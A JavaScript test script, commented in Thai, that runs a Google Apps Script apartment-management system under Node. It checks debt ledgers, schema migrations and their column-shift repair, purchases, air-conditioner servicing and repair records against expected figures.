/** โหลดไฟล์ .gs ทั้งหมดเข้ามาใน global scope แล้วรันตรวจสอบตรรกะ */
require('./mock-gas.js');
const fs = require('fs'), path = require('path'), vm = require('vm');

const SRC = path.join(__dirname, '..', 'src');
const order = ['Config.gs','Util.gs','Setup.gs','Users.gs','Auth.gs','Settings.gs','Drive.gs','Ocr.gs',
               'Seed.gs','Finance.gs','Backup.gs','Migrate.gs',
               'Debt.gs','Purchase.gs','Maintenance.gs','Building.gs','Dashboard.gs',
               'BillCalc.gs','BillSettings.gs','BillMeterCalc.gs','BillMeters.gs','BillInvoices.gs','BillPayments.gs','BillReport.gs','BillPromptPay.gs','BillDoc.gs','HorgaImport.gs','Tenancy.gs','Contract.gs','Booking.gs','BookingCalendar.gs','MoveIn.gs','MoveOut.gs','Transfer.gs','MoveInWizard.gs','RoomCondition.gs','TenantDocs.gs','Sign.gs','Line.gs','LineDoc.gs','Api.gs','Sync.gs','Web.gs','Notify.gs'];
order.forEach(f => vm.runInThisContext(fs.readFileSync(path.join(SRC, f), 'utf8'), { filename: f }));

let pass = 0, fail = 0;
function check(name, actual, expected) {
  const ok = JSON.stringify(actual) === JSON.stringify(expected);
  if (ok) { pass++; console.log('  ✓ ' + name); }
  else { fail++; console.log('  ✗ ' + name + '\n      ได้: ' + JSON.stringify(actual) + '\n      ควรได้: ' + JSON.stringify(expected)); }
}
function near(name, actual, expected, tol = 1) {
  const ok = Math.abs(Number(actual) - Number(expected)) <= tol;
  if (ok) { pass++; console.log('  ✓ ' + name + ' (' + actual + ')'); }
  else { fail++; console.log('  ✗ ' + name + ' ได้ ' + actual + ' ควรได้ ~' + expected); }
}

console.log('\n── 1. ตัวช่วยแปลงค่า ──');
check('toNumber_ "1,234.50"', toNumber_('1,234.50'), 1234.5);
check('toNumber_ ""', toNumber_(''), null);
check('toDate_ 26/04/26 (D/M/YY)', toIsoDate_('26/04/26'), '2026-04-26');
check('toDate_ 5/20/2026 (M/D/YYYY)', toIsoDate_('5/20/2026'), '2026-05-20');
check('toDate_ 2026-08-23 (ISO)', toIsoDate_('2026-08-23'), '2026-08-23');
check('toDate_ พ.ศ. 19/01/2565', toIsoDate_('19/01/2565'), '2022-01-19');
check('addMonths_ 31/1 +1 ไม่ล้นเดือน', toIsoDate_(addMonths_('2026-01-31', 1)), '2026-02-28');
check('addMonths_ +12', toIsoDate_(addMonths_('2025-06-15', 12)), '2026-06-15');
check('floorOf_ 415', floorOf_('415'), 4);
check('ROOMS มี 24 ห้อง', ROOMS.length, 24);

console.log('\n── 2. ติดตั้งระบบ ──');
setupSystem();
check('สร้างครบทุกชีต', hostSheets_().every(n => !!SpreadsheetApp.getActiveSpreadsheet().getSheetByName(n)), true);
check('ทะเบียนห้อง 24 แถว', readRows_(SHEETS.ROOMS).length, 24);
check('setupSystem ซ้ำไม่สร้างห้องเกิน', (setupSystem(), readRows_(SHEETS.ROOMS).length), 24);

console.log('\n── 2b. ตาราง Bill เก็บบน Cloudflare อย่างเดียว ──');
check('BILL_SHEETS มี 27 ตาราง', BILL_SHEETS.length, 27);
check('ตาราง Bill ไม่ซิงก์', BILL_SHEETS.every(n => !syncable_(n)), true);
check('Apps Script ไม่สร้างตาราง Bill', BILL_SHEETS.some(n => !!SpreadsheetApp.getActiveSpreadsheet().getSheetByName(n)), false);
check('ส่งออกให้อีกฝั่งไม่มีตาราง Bill', BILL_SHEETS.some(n => n in syncExport_().sheets), false);
check('สำรอง JSON ฝั่ง Apps Script ไม่มีตาราง Bill', BILL_SHEETS.some(n => n in exportAll_().sheets), false);
check('ค่าเริ่มต้นวันออกบิล 31 / ครบกำหนด 10', [getSetting_('bill_issue_day',''), getSetting_('bill_due_day','')].map(String), ['31','10']);
check('SCHEMA_VERSION ยังเป็น 10', SCHEMA_VERSION, 10);

console.log('\n── 3. นำเข้าข้อมูลเดิม ──');
seedHistoricalData();
check('ก้อนหนี้ 4 รายการ', readRows_(SHEETS.DEBTS).length, 4);
check('รายการชำระ 40 รายการ (32 หลัก + 8 ดอกเบี้ย)', readRows_(SHEETS.DEBT_PAYMENTS).length, 40);
check('รายการซื้อ 94 รายการ', readRows_(SHEETS.PURCHASES).length, 94);
check('ล้างแอร์ 41 ครั้ง', readRows_(SHEETS.AC_SERVICE).length, 41);
check('ซ่อมแซมห้อง 42 รายการ', readRows_(SHEETS.ROOM_REPAIRS).length, 42);
check('ซ่อมตึก 4 รายการ', readRows_(SHEETS.BUILDING_REPAIRS).length, 4);
check('ทรัพย์สิน 72 รายการ (24 ห้อง × 3)', readRows_(SHEETS.ASSETS).length, 72);
check('seed ซ้ำไม่ทำงาน', (seedHistoricalData(), readRows_(SHEETS.PURCHASES).length), 94);

console.log('\n── 4. ยอดหนี้ตรงกับชีตเดิม ──');
const main = debtSummary_('หนี้หลัก', 'all');
near('ยอดหนี้ทั้งหมด = 13,151,000', main.totalDebt, 13151000, 0);
near('ชำระแล้ว = 5,049,654', main.paid, 5049654, 0);
near('คงเหลือ = 8,101,346', main.remaining, 8101346, 1);
near('ความคืบหน้า ~38.4%', main.percent, 38.4, 0.2);
check('รวมความคืบหน้ารายก้อน = ยอดชำระรวม',
  Math.round(main.debts.reduce((a, d) => a + d.paid, 0)), Math.round(main.paid));
const sub = debtSummary_('หนี้รอง', 'all');
near('หนี้รอง ยอดตั้งต้น 1,000,000', sub.totalDebt, 1000000, 0);
near('หนี้รอง ดอกเบี้ยที่จ่าย 47,600', sub.interestPaid, 2200 * 7 + 32200, 0);
near('หนี้รอง เงินต้นยังไม่ลด', sub.paid, 0, 0);

console.log('\n── 4b. แยกเงินต้น/ดอกเบี้ย ──');
{
  const pay = saveDebtPayment_({ ledger: 'หนี้รอง', payDate: '2026-08-30', principal: 30000, interest: 2200 });
  check('บันทึกทั้งสองช่องได้', [pay.principal, pay.interest], [30000, 2200]);
  check('รวมที่โอนคิดให้อัตโนมัติ', pay.amount, 32200);
  const before = debtSummary_('หนี้รอง', 'all');
  check('เงินต้นไปลดยอดหนี้', before.paid, 30000);
  check('ดอกเบี้ยไม่ลดยอดหนี้ แต่ถูกนับแยก', before.interestPaid, 2200 * 7 + 32200 + 2200);
  check('คงเหลือ = ตั้งต้น − เงินต้น', before.remaining, 1000000 - 30000);

  const edited = saveDebtPayment_(Object.assign({}, pay, { principal: 25000, interest: 2200 }));
  check('แก้แล้วรวมใหม่ให้เอง', edited.amount, 27200);
  check('ยอดคงเหลือขยับตาม', debtSummary_('หนี้รอง', 'all').remaining, 1000000 - 25000);

  const only = saveDebtPayment_({ ledger: 'หนี้รอง', payDate: '2026-09-20', interest: 2200 });
  check('กรอกแค่ดอกเบี้ยได้ เงินต้นเป็น 0', [only.principal, only.amount], [0, 2200]);
  check('เงินต้นรวมไม่เปลี่ยน', debtSummary_('หนี้รอง', 'all').paid, 25000);

  deleteDebtPayment_(pay.id); deleteDebtPayment_(only.id);
  check('ลบแล้วยอดกลับเป็น 0', debtSummary_('หนี้รอง', 'all').paid, 0);
}

console.log('\n── 4c. ย้ายข้อมูลจากโครงเดิม (คอลัมน์ต้องไม่เลื่อน) ──');
{
  // จำลองชีตรุ่นเก่า: จำนวนเงิน + ประเภทการชำระ
  const ss = SpreadsheetApp.getActiveSpreadsheet();
  const name = SHEETS.DEBT_PAYMENTS;
  const oldHeaders = ['รหัส','รหัสหนี้','ประเภทบัญชี','วันที่ชำระ','ปี (ค.ศ.)','งวดที่',
                      'จำนวนเงิน','ประเภทการชำระ','ช่องทาง','ผู้ชำระ','สลิปการโอน','หมายเหตุ','แก้ไขล่าสุด'];
  const oldRows = [
    ['PAY-A','','หนี้หลัก','2026-01-21',2026,'1/2569', 80000,'เงินต้น','โอนธนาคาร','','', 'งวดเดือนมกราคม',''],
    ['PAY-B','','หนี้รอง','2026-08-30',2026,'',        32200,'ดอกเบี้ย','โอน QR','','',  'ดอกเบี้ยป้าตา',''],
    ['PAY-C','','หนี้หลัก','2026-03-13',2026,'3/2569', 80000,'',        'โอนธนาคาร','','','ไม่ระบุประเภท',''],
    ['PAY-D','','หนี้รอง','2026-02-10',2026,'',          500,'ค่าธรรมเนียม','เงินสด','','','ค่าโอน','']
  ];
  const sh = ss.getSheetByName(name);
  sh.getRange(1, 1, sh.getLastRow(), Math.max(sh.getLastColumn(), oldHeaders.length)).clearContent();
  sh.getRange(1, 1, 1, oldHeaders.length).setValues([oldHeaders]);
  sh.getRange(2, 1, oldRows.length, oldHeaders.length).setValues(oldRows);
  PropertiesService.getScriptProperties().deleteProperty('SCHEMA_VERSION');

  const res = runMigrations_();
  check('ตัวย้ายข้อมูลทำงาน', res.migrated, true);
  check('จำนวนแถวครบเท่าเดิม', readRows_(name).length, 4);

  const byId = {};
  readRows_(name).forEach(r => { byId[r.id] = r; });

  check('เงินต้นเดิม → ช่องเงินต้น', [byId['PAY-A'].principal, byId['PAY-A'].interest], [80000, 0]);
  check('ดอกเบี้ยเดิม → ช่องดอกเบี้ย', [byId['PAY-B'].principal, byId['PAY-B'].interest], [0, 32200]);
  check('ไม่ระบุประเภท → นับเป็นเงินต้น', [byId['PAY-C'].principal, byId['PAY-C'].interest], [80000, 0]);
  check('ค่าธรรมเนียมเดิม → ดอกเบี้ย', [byId['PAY-D'].principal, byId['PAY-D'].interest], [0, 500]);
  check('ค่าธรรมเนียมเดิมมีบันทึกไว้ในหมายเหตุ',
    byId['PAY-D'].note.indexOf('เดิมบันทึกเป็นค่าธรรมเนียม') >= 0, true);

  check('คอลัมน์อื่นไม่เลื่อน: วันที่', byId['PAY-A'].payDate, '2026-01-21');
  // ค่าเดิมในกรณีทดสอบคือ "1/2569" — ตัวย้ายรุ่น 8 แปลงปีเป็น ค.ศ. ให้ด้วย
  // ยังอยู่คอลัมน์เดิม (นี่คือสิ่งที่ข้อนี้ตรวจ) แค่ปีเปลี่ยนหน่วย
  check('คอลัมน์อื่นไม่เลื่อน: งวด (แปลงเป็น ค.ศ. แล้ว)', byId['PAY-A'].installment, '1/2026');
  check('คอลัมน์อื่นไม่เลื่อน: ช่องทาง', byId['PAY-B'].channel, 'โอน QR');
  check('คอลัมน์อื่นไม่เลื่อน: หมายเหตุ', byId['PAY-B'].note, 'ดอกเบี้ยป้าตา');
  check('คอลัมน์อื่นไม่เลื่อน: บัญชี', byId['PAY-B'].ledger, 'หนี้รอง');
  check('รวมที่โอนถูกเติมให้', [byId['PAY-A'].amount, byId['PAY-B'].amount], [80000, 32200]);

  check('ยอดชำระหลังย้าย', debtSummary_('หนี้หลัก', 'all').paid, 160000);
  check('ดอกเบี้ยหลังย้าย', debtSummary_('หนี้รอง', 'all').interestPaid, 32700);

  check('รันย้ายซ้ำไม่ทำอะไรอีก', runMigrations_().migrated, false);
  check('ข้อมูลยังครบหลังรันซ้ำ', readRows_(name).length, 4);

  // คืนสภาพเดิมให้เทสต์ข้อถัดไป
  clearSheet_(name);
  seedDebtPayments_();
}

console.log('\n── 4c-2. ย้ายชีตก้อนหนี้ไปโครงแม่-ลูก ──');
{
  const ss = SpreadsheetApp.getActiveSpreadsheet();
  const name = SHEETS.DEBTS;
  const oldHeaders = ['รหัส','ประเภทบัญชี','รายการหนี้','เจ้าหนี้','วันที่ก่อหนี้','ยอดหนี้ตั้งต้น',
                      'ดอกเบี้ย/เดือน','กำหนดชำระ (วันที่)','ยอดผ่อนต่อเดือน','สถานะ','หมายเหตุ','แก้ไขล่าสุด'];
  const oldRows = [
    ['D1','หนี้หลัก','ซื้อที่ดิน The M Corner AP','ครอบครัว','2018-03-07',4700000,'',20,80000,'กำลังผ่อน','ยืมป้าตา',''],
    ['D2','หนี้หลัก','ค่าก่อสร้าง The M Corner AP','ครอบครัว','2021-01-04',8400000,'',20,80000,'กำลังผ่อน','',''],
    ['D3','หนี้รอง','เงินยืมป้าตา (ทุนซื้อที่ดิน)','ป้าตา','2018-03-07',1000000,2200,20,'','กำลังผ่อน','','']
  ];
  const sh = ss.getSheetByName(name);
  sh.getRange(1, 1, sh.getLastRow(), Math.max(sh.getLastColumn(), oldHeaders.length)).clearContent();
  sh.getRange(1, 1, 1, oldHeaders.length).setValues([oldHeaders]);
  sh.getRange(2, 1, oldRows.length, oldHeaders.length).setValues(oldRows);
  PropertiesService.getScriptProperties().setProperty('SCHEMA_VERSION', '2');

  runMigrations_();
  const after = {};
  readRows_(name).forEach(r => { after[r.id] = r; });
  check('จำนวนก้อนหนี้ครบ', Object.keys(after).length, 3);
  check('ผูกป้าตาเข้ากับที่ดินให้ตอนย้ายข้อมูล', after['D3'].parentId, 'D1');
  check('ก้อนอื่นไม่ถูกผูกมั่ว', [after['D1'].parentId, after['D2'].parentId], ['', '']);
  check('คอลัมน์ไม่เลื่อน: เจ้าหนี้', after['D3'].creditor, 'ป้าตา');
  check('คอลัมน์ไม่เลื่อน: ยอดตั้งต้น', after['D3'].principal, 1000000);
  check('คอลัมน์ไม่เลื่อน: ดอกเบี้ย/เดือน', after['D3'].interestPerMonth, 2200);
  check('คอลัมน์ไม่เลื่อน: สถานะ', after['D2'].status, 'กำลังผ่อน');
  near('ยอดรวมหลังย้ายไม่นับซ้ำ', debtOverview_().totalDebt, 13100000, 0);

  clearSheet_(name);
  seedDebts_();
}

console.log('\n── 4d. ก้อนหนี้แม่-ลูก (ป้าตาเป็นส่วนหนึ่งของที่ดิน) ──');
{
  const debts = readRows_(SHEETS.DEBTS);
  const land = debts.find(d => d.title.indexOf('ซื้อที่ดิน') >= 0);
  const pata = debts.find(d => d.title.indexOf('ป้าตา') >= 0);
  check('ผูกป้าตาเข้ากับที่ดินให้อัตโนมัติ', pata.parentId, land.id);

  // ── ก่อนจ่ายคืนป้าตา ──
  const ov0 = debtOverview_();
  near('ยอดหนี้รวมไม่นับซ้ำ = 13,151,000 (ไม่ใช่ 14,151,000)', ov0.totalDebt, 13151000, 0);
  near('คงเหลือรวม = 8,101,346', ov0.remaining, 8101346, 1);
  near('หนี้หลักชำระแล้ว 5,049,654', debtSummary_('หนี้หลัก','all').paid, 5049654, 0);
  near('หนี้รองยังไม่จ่ายเงินต้น', debtSummary_('หนี้รอง','all').paid, 0, 0);
  near('หนี้รองจ่ายดอกเบี้ยแล้ว 47,600', debtSummary_('หนี้รอง','all').interestPaid, 47600, 0);
  check('หนี้หลักนับเฉพาะรายการของตัวเอง 32 รายการ', debtSummary_('หนี้หลัก','all').paymentCount, 32);

  // ── จ่ายคืนป้าตา 100,000 (เงินต้น) ──
  const pay = saveDebtPayment_({ ledger:'หนี้รอง', debtId: pata.id, payDate:'2026-09-15',
                                 principal: 100000, interest: 2200 });

  const sub = debtSummary_('หนี้รอง','all');
  near('หนี้รอง: ชำระแล้ว 100,000', sub.paid, 100000, 0);
  near('หนี้รอง: คงเหลือ 900,000', sub.remaining, 900000, 0);

  const main = debtSummary_('หนี้หลัก','all');
  check('หนี้หลัก: นับรายการของป้าตาที่มีเงินต้นเข้ามาด้วย', main.paymentCount, 33);
  near('หนี้หลัก: ยอดชำระเพิ่มตามป้าตา', main.paid, 5049654 + 100000, 0);
  near('หนี้หลัก: คงเหลือลดลง 100,000', main.remaining, 8101346 - 100000, 1);
  near('หนี้หลัก: ยอดหนี้ตั้งต้นไม่เปลี่ยน', main.totalDebt, 13151000, 0);

  const landCard = main.debts.find(x => x.id === land.id);
  near('การ์ดที่ดิน: ยอดที่มาจากก้อนย่อย = 100,000', landCard.paidFromChildren, 100000, 0);
  check('การ์ดที่ดิน: แสดงก้อนย่อย 1 ก้อน', landCard.children.length, 1);
  check('การ์ดที่ดิน: ก้อนย่อยคือป้าตา', landCard.children[0].id, pata.id);
  near('การ์ดที่ดิน: ก้อนย่อยคงเหลือ 900,000', landCard.children[0].remaining, 900000, 0);

  const pataCard = debtSummary_('หนี้รอง','all').debts.find(x => x.id === pata.id);
  check('การ์ดป้าตา: บอกว่าเป็นส่วนหนึ่งของที่ดิน', pataCard.parentTitle, land.title);

  const ov1 = debtOverview_();
  near('ยอดรวม: ชำระแล้วเพิ่ม 100,000', ov1.paid, 5049654 + 100000, 0);
  near('ยอดรวม: คงเหลือลด 100,000', ov1.remaining, 8101346 - 100000, 1);
  near('ยอดรวม: ยอดหนี้ยังเท่าเดิม', ov1.totalDebt, 13151000, 0);
  near('ยอดรวม: ดอกเบี้ยรวมทั้งระบบ', ov1.interestPaid, 47600 + 2200, 0);

  const y2026 = debtSummary_('หนี้หลัก','all').byYear.find(y => y.year === 2026);
  check('ตารางรายปีของหนี้หลักนับรายการของป้าตาด้วย', y2026.principal >= 100000, true);

  // ── ลบแล้วต้องกลับเป็นเดิมทุกตัวเลข ──
  deleteDebtPayment_(pay.id);
  near('ลบแล้วหนี้หลักกลับเป็นเดิม', debtSummary_('หนี้หลัก','all').paid, 5049654, 0);
  near('ลบแล้วยอดรวมกลับเป็นเดิม', debtOverview_().remaining, 8101346, 1);

  // ── กันผูกวน ──
  let cycle = false;
  try { saveDebt_(Object.assign({}, land, { parentId: pata.id })); } catch (e) { cycle = true; }
  check('ผูกวนกลับมาหาตัวเองไม่ได้', cycle, true);
  let self = false;
  try { saveDebt_(Object.assign({}, land, { parentId: land.id })); } catch (e) { self = true; }
  check('ผูกเป็นส่วนหนึ่งของตัวเองไม่ได้', self, true);
  near('ที่ดินยังไม่มีแม่หลังลองผูกวน', debtOverview_().totalDebt, 13151000, 0);
}

console.log('\n── 4e-0. ต้นเหตุ: อัปเดตโค้ดทับชีตโครงเก่าแล้วต้องไม่เลื่อน ──');
{
  // นี่คือสถานการณ์จริงที่ทำข้อมูลพัง: ชีตยังเป็นโครงเก่า แล้วรัน setupSystem ของโค้ดใหม่
  const ss = SpreadsheetApp.getActiveSpreadsheet();
  const dSh = ss.getSheetByName(SHEETS.DEBTS);
  const oldDebtHeaders = ['รหัส','ประเภทบัญชี','รายการหนี้','เจ้าหนี้','วันที่ก่อหนี้','ยอดหนี้ตั้งต้น',
                          'ดอกเบี้ย/เดือน','กำหนดชำระ (วันที่)','ยอดผ่อนต่อเดือน','สถานะ','หมายเหตุ','แก้ไขล่าสุด'];
  dSh.getRange(1, 1, dSh.getLastRow(), 14).clearContent();
  dSh.getRange(1, 1, 1, 12).setValues([oldDebtHeaders]);
  dSh.getRange(2, 1, 1, 12).setValues([
    ['X1','หนี้หลัก','ซื้อที่ดิน The M Corner AP','ครอบครัว','2018-03-07',4700000,'',20,80000,'กำลังผ่อน','ยืมป้าตา','']
  ]);

  const pSh = ss.getSheetByName(SHEETS.DEBT_PAYMENTS);
  const oldPayHeaders = ['รหัส','รหัสหนี้','ประเภทบัญชี','วันที่ชำระ','ปี (ค.ศ.)','งวดที่',
                         'จำนวนเงิน','ประเภทการชำระ','ช่องทาง','ผู้ชำระ','สลิปการโอน','หมายเหตุ','แก้ไขล่าสุด'];
  pSh.getRange(1, 1, pSh.getLastRow(), 14).clearContent();
  pSh.getRange(1, 1, 1, 13).setValues([oldPayHeaders]);
  pSh.getRange(2, 1, 2, 13).setValues([
    ['Y1','','หนี้หลัก','2026-01-21',2026,'1/2569',80000,'เงินต้น','โอนธนาคาร','มิกซ์','','งวดมกราคม',''],
    ['Y2','','หนี้รอง','2026-08-30',2026,'',       32200,'ดอกเบี้ย','โอน QR','','','ดอกเบี้ยป้าตา','']
  ]);
  PropertiesService.getScriptProperties().deleteProperty('SCHEMA_VERSION');

  setupSystem();   // ← ตรงนี้เคยทำข้อมูลเลื่อน

  const d = readRows_(SHEETS.DEBTS).find(r => r.id === 'X1');
  check('ต้นเหตุแก้แล้ว: ยอดตั้งต้นไม่เพี้ยน', d.principal, 4700000);
  check('ต้นเหตุแก้แล้ว: เจ้าหนี้อยู่ที่เดิม', d.creditor, 'ครอบครัว');
  check('ต้นเหตุแก้แล้ว: ไม่มีใครไปโผล่ในช่องแม่', d.parentId, '');
  check('ต้นเหตุแก้แล้ว: กำหนดชำระอยู่ที่เดิม', d.dueDay, 20);
  check('ต้นเหตุแก้แล้ว: สถานะอยู่ที่เดิม', d.status, 'กำลังผ่อน');
  check('ต้นเหตุแก้แล้ว: หมายเหตุอยู่ที่เดิม', d.note, 'ยืมป้าตา');

  const pay = {};
  readRows_(SHEETS.DEBT_PAYMENTS).forEach(r => { pay[r.id] = r; });
  check('ต้นเหตุแก้แล้ว: เงินต้นถูกแยกถูกต้อง', [pay['Y1'].principal, pay['Y1'].interest], [80000, 0]);
  check('ต้นเหตุแก้แล้ว: ดอกเบี้ยถูกแยกถูกต้อง', [pay['Y2'].principal, pay['Y2'].interest], [0, 32200]);
  check('ต้นเหตุแก้แล้ว: ช่องทางอยู่ที่เดิม', [pay['Y1'].channel, pay['Y2'].channel], ['โอนธนาคาร', 'โอน QR']);
  check('ต้นเหตุแก้แล้ว: ผู้ชำระอยู่ที่เดิม', pay['Y1'].payer, 'มิกซ์');
  check('ต้นเหตุแก้แล้ว: หมายเหตุอยู่ที่เดิม', pay['Y1'].note, 'งวดมกราคม');
  near('ต้นเหตุแก้แล้ว: ยอดหนี้ถูกต้อง', debtSummary_('หนี้หลัก','all').totalDebt, 4700000, 0);

  clearSheet_(SHEETS.DEBTS); clearSheet_(SHEETS.DEBT_PAYMENTS);
  seedDebts_(); seedDebtPayments_();
}

console.log('\n── 4e. จำลองอาการคอลัมน์เลื่อน แล้วซ่อมกลับ ──');
{
  const ss = SpreadsheetApp.getActiveSpreadsheet();
  const serial = n => new Date(Date.UTC(1899, 11, 30) + n * 86400000);

  // ── สร้างสภาพเสียให้เหมือนของจริงเป๊ะ ──
  // โค้ดรุ่นก่อนเขียนหัวใหม่ทับข้อมูลโครงเก่า แล้วอ่านชื่อหัวใหม่ไปเทียบตำแหน่งเก่า
  // ผลคือค่าทุกช่องเลื่อนไป 1 ตำแหน่ง และยอดตั้งต้นถูกเก็บเป็นวันที่
  const dSh = ss.getSheetByName(SHEETS.DEBTS);
  dSh.getRange(1, 1, dSh.getLastRow(), 14).clearContent();
  dSh.getRange(1, 1, 1, 13).setValues([SCHEMA[SHEETS.DEBTS].map(c => c.label)]);
  dSh.getRange(2, 1, 2, 13).setValues([
    ['D1','หนี้หลัก','ซื้อที่ดิน The M Corner AP','ครอบครัว', serial(42800), serial(4700000),
     '', 20, 80000, 'กำลังผ่อน', 'ยืมป้าตา 1 ล้านบาท', new Date('2026-08-31T15:42:56Z'), ''],
    ['D2','หนี้รอง','เงินยืมป้าตา (ทุนซื้อที่ดิน)','ป้าตา', serial(42800), serial(1000000),
     2200, 20, '', 'กำลังผ่อน', 'ชำระดอกเบี้ยเดือนละ 2,200 บาท', new Date('2026-08-31T15:42:56Z'), '']
  ]);

  const pSh = ss.getSheetByName(SHEETS.DEBT_PAYMENTS);
  pSh.getRange(1, 1, pSh.getLastRow(), 14).clearContent();
  pSh.getRange(1, 1, 1, 14).setValues([SCHEMA[SHEETS.DEBT_PAYMENTS].map(c => c.label)]);
  pSh.getRange(2, 1, 3, 14).setValues([
    // principal=ยอดเดิม, interest=0, amount=ยอดเดิม, channel←ผู้ชำระ, payer←สลิป, slips←หมายเหตุ, note←แก้ไขล่าสุด
    ['P1','','หนี้หลัก','2026-01-21',2026,'1/2569', 80000, 0, 80000, '', '', 'นำเข้าจากชีตเดิม', new Date('2026-08-31T15:42:56Z'), ''],
    ['P2','','หนี้รอง','2026-08-30',2026,'',        32200, 0, 32200, '', '', 'ดอกเบี้ยป้าตา — นำเข้าจากชีตเดิม', new Date('2026-08-31T15:42:56Z'), ''],
    ['P3','','หนี้หลัก','2026-03-13',2026,'3/2569', 80000, 0, 80000, '', '', 'นำเข้าจากชีตเดิม', new Date('2026-08-31T15:42:56Z'), '']
  ]);

  // ── ยืนยันว่าอาการตรงกับที่ผู้ใช้เจอ ──
  const broken = debtSummary_('หนี้หลัก', 'all');
  check('อาการตรงกับที่เจอจริง: ยอดหนี้กลายเป็น 0', broken.totalDebt, 0);
  const brokenLand = readRows_(SHEETS.DEBTS)[0];
  check('อาการ: parentId กลายเป็นชื่อเจ้าหนี้', brokenLand.parentId, 'ครอบครัว');
  check('อาการ: ดอกเบี้ย/เดือน กลายเป็นวันครบกำหนด', brokenLand.interestPerMonth, 20);
  check('อาการ: หมายเหตุกลายเป็นวันที่', !!toDate_(readRows_(SHEETS.DEBT_PAYMENTS)[0].note), true);

  // ── ซ่อม ──
  REPAIR();

  const dFixed = {};
  readRows_(SHEETS.DEBTS).forEach(r => { dFixed[r.id] = r; });
  check('ซ่อมแล้ว: ยอดตั้งต้นที่ดินกลับมา 4,700,000', dFixed['D1'].principal, 4700000);
  check('ซ่อมแล้ว: ยอดตั้งต้นป้าตากลับมา 1,000,000', dFixed['D2'].principal, 1000000);
  check('ซ่อมแล้ว: เจ้าหนี้กลับที่เดิม', [dFixed['D1'].creditor, dFixed['D2'].creditor], ['ครอบครัว', 'ป้าตา']);
  check('ซ่อมแล้ว: วันที่ก่อหนี้กลับมาเป็นวันที่จริง', dFixed['D1'].startDate, '2017-03-06');
  check('ซ่อมแล้ว: ดอกเบี้ย/เดือน ถูกต้อง', [dFixed['D1'].interestPerMonth, dFixed['D2'].interestPerMonth], [null, 2200]);
  check('ซ่อมแล้ว: กำหนดชำระกลับมาเป็น 20', dFixed['D1'].dueDay, 20);
  check('ซ่อมแล้ว: สถานะกลับมาถูก', dFixed['D1'].status, 'กำลังผ่อน');
  check('ซ่อมแล้ว: หมายเหตุกลับมาถูก', dFixed['D1'].note, 'ยืมป้าตา 1 ล้านบาท');
  check('ซ่อมแล้ว: ผูกป้าตาเข้ากับที่ดินให้ใหม่', dFixed['D2'].parentId, 'D1');

  const pFixed = {};
  readRows_(SHEETS.DEBT_PAYMENTS).forEach(r => { pFixed[r.id] = r; });
  check('ซ่อมแล้ว: รายการเงินต้นยังเป็นเงินต้น', [pFixed['P1'].principal, pFixed['P1'].interest], [80000, 0]);
  check('ซ่อมแล้ว: รายการดอกเบี้ยกู้กลับเป็นดอกเบี้ย', [pFixed['P2'].principal, pFixed['P2'].interest], [0, 32200]);
  check('ซ่อมแล้ว: ช่องทางกู้คืนจากข้อมูลตั้งต้น', [pFixed['P1'].channel, pFixed['P2'].channel], ['โอนธนาคาร', 'โอน QR']);
  check('ซ่อมแล้ว: หมายเหตุกลับมาเป็นข้อความ', pFixed['P1'].note, 'นำเข้าจากชีตเดิม');
  check('ซ่อมแล้ว: แก้ไขล่าสุดกลับมาเป็นวันที่', pFixed['P1'].updatedAt, '2026-08-31');

  const okMain = debtSummary_('หนี้หลัก', 'all');
  near('ซ่อมแล้ว: ยอดหนี้หลักกลับมา 4,700,000', okMain.totalDebt, 4700000, 0);
  near('ซ่อมแล้ว: ชำระแล้ว 160,000', okMain.paid, 160000, 0);
  near('ซ่อมแล้ว: ดอกเบี้ยหนี้รอง 32,200', debtSummary_('หนี้รอง', 'all').interestPaid, 32200, 0);

  // รันซ้ำต้องไม่ทำอะไรอีก
  const again = REPAIR();
  check('รันซ่อมซ้ำแล้วบอกว่าปกติดี', again.indexOf('ปกติดี') > 0, true);
  near('รันซ่อมซ้ำแล้วยอดไม่เพี้ยน', debtSummary_('หนี้หลัก', 'all').totalDebt, 4700000, 0);

  clearSheet_(SHEETS.DEBTS); clearSheet_(SHEETS.DEBT_PAYMENTS);
  seedDebts_(); seedDebtPayments_();
}

console.log('\n── 5. รายการซื้อของ ──');
const buy = purchaseSummary_('all');
near('ยอดรวมทั้งหมด = 856,404', buy.grandTotal, 856404, 0);
check('จำนวน 94 รายการ', buy.grandCount, 94);
const y2026 = buy.byYear.find(y => y.year === 2026);
near('ปี 2026 = 28,676', y2026.total, 28676, 0);
check('ปี 2026 มี 16 รายการ', y2026.count, 16);
near('ปี 2020 = 616,445', buy.byYear.find(y => y.year === 2020).total, 616445, 0);
check('ยอดรวมทุกปี = ยอดรวมทั้งหมด',
  Math.round(buy.byYear.reduce((a, y) => a + y.total, 0)), 856404);

console.log('\n── 6. ล้างแอร์ ──');
const ac = acMatrix_('2026');
check('ตาราง 24 ห้อง', ac.rooms.length, 24);
check('ห้อง 516 ล้างปี 2026 1 รอบ', ac.rooms.find(r => r.room === '516').roundsInYear, 1);
check('ห้อง 111 ไม่เคยล้าง', ac.rooms.find(r => r.room === '111').state, 'ยังไม่เคยล้าง');
check('ห้อง 311 ล้างล่าสุด 2026-03-01', ac.rooms.find(r => r.room === '311').lastService, '2026-03-01');
check('nextDue = ล่าสุด + 6 เดือน', ac.rooms.find(r => r.room === '311').nextDue, '2026-09-01');
const acAll = acMatrix_('all');
check('รวมทุกรอบ = 41', acAll.rooms.reduce((a, r) => a + r.roundsInYear, 0), 41);

console.log('\n── 7. ซ่อมแซม ──');
const fix = repairMatrix_('2026');
check('ห้อง 415 มีงานปี 2026', fix.rooms.find(r => r.room === '415').count, 1);
check('งานทั้งหมดปี 2026', fix.totalJobs, readRows_(SHEETS.ROOM_REPAIRS).filter(r => String(r.year) === '2026').length);
const bld = buildingSummary_('all');
check('งานตึกทั้งหมด 4', bld.total, 4);

console.log('\n── 8. CRUD ──');
const p = savePurchase_({ item: 'ทดสอบสินค้า', buyDate: '2026-08-31', price: 1500, qty: 2, warrantyMonths: 12, category: 'อื่น ๆ' });
check('สร้างรายการซื้อได้', !!p.id, true);
check('คำนวณวันหมดประกันอัตโนมัติ', p.warrantyEnd, '2027-08-31');
const p2 = savePurchase_(Object.assign({}, p, { price: 1800 }));
check('แก้ไขแล้วไม่เพิ่มแถวใหม่', readRows_(SHEETS.PURCHASES).length, 95);
near('แก้ไขราคาสำเร็จ', findRow_(SHEETS.PURCHASES, p.id).price, 1800, 0);
deletePurchase_(p.id);
check('ลบสำเร็จ', readRows_(SHEETS.PURCHASES).length, 94);

const acRec = saveAcService_({ room: '111', bookDate: '2026-09-15' });
